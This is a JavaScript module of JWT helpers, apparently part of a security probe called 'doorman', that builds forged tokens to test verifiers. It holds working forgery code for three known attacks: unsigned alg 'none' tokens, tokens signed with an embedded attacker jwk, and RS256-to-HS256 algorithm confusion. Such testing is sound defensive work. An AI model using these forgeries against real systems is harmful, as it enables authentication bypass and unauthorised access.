// Minimal JWT helpers for building deliberately bad tokens. No dependencies.
import { generateKeyPairSync, createSign, createHmac, createPublicKey, randomBytes } from 'node:crypto';

export const b64url = (buf) => Buffer.from(buf).toString('base64url');
const enc = (obj) => b64url(JSON.stringify(obj));

export function decodeJwt(token) {
  try {
    const [h, p] = String(token).split('.');
    if (!h || !p) return null;
    return {
      header: JSON.parse(Buffer.from(h, 'base64url').toString('utf8')),
      payload: JSON.parse(Buffer.from(p, 'base64url').toString('utf8')),
    };
  } catch {
    return null;
  }
}

const now = () => Math.floor(Date.now() / 1000);

// Forged tokens copy the real token's claims when one is available, so the only thing
// wrong with them is the signature. Otherwise they use the advertised issuer and resource.
function claims({ issuer, audience, scope, expOffset = 3600 }) {
  return {
    iss: issuer || 'https://doorman.invalid/',
    sub: 'doorman-probe', // never copied from a real token, so forged tokens are safe to show in reports
    aud: audience,
    iat: now() - 60,
    exp: now() + expOffset,
    scope: scope || 'doorman:probe',
    jti: b64url(randomBytes(12)),
  };
}

// alg "none": no signature at all.
export function forgeNoneToken(opts) {
  return `${enc({ alg: 'none', typ: 'JWT' })}.${enc(claims(opts))}.`;
}

// Signed with a freshly generated RSA key that is embedded in the jwk header.
// A server that trusts header keys will accept it.
export function forgeEmbeddedJwkToken(opts) {
  const { publicKey, privateKey } = generateKeyPairSync('rsa', { modulusLength: 2048 });
  const jwk = publicKey.export({ format: 'jwk' });
  const header = { alg: 'RS256', typ: 'at+jwt', kid: 'doorman-attacker', jwk };
  const data = `${enc(header)}.${enc(claims(opts))}`;
  const sig = createSign('RSA-SHA256').update(data).sign(privateKey);
  return `${data}.${b64url(sig)}`;
}

// HS256 token whose HMAC secret is the server's own public key in PEM form.
// Vulnerable verifiers pass the RSA public key straight to an HMAC check when the header says HS256.
export function forgeAlgConfusionTokens(jwk, opts) {
  const key = createPublicKey({ key: jwk, format: 'jwk' });
  const pems = [
    key.export({ type: 'spki', format: 'pem' }),
    key.export({ type: 'pkcs1', format: 'pem' }),
  ];
  return pems.map((pem) => {
    const header = { alg: 'HS256', typ: 'JWT' };
    if (jwk.kid) header.kid = jwk.kid;
    const data = `${enc(header)}.${enc(claims(opts))}`;
    return `${data}.${b64url(createHmac('sha256', pem).update(data).digest())}`;
  });
}

export function garbageToken() {
  return `doorman-${randomBytes(24).toString('hex')}`;
}

export function malformedToken() {
  return 'eyJhbGciOi.%%%not-base64%%%.???';
}
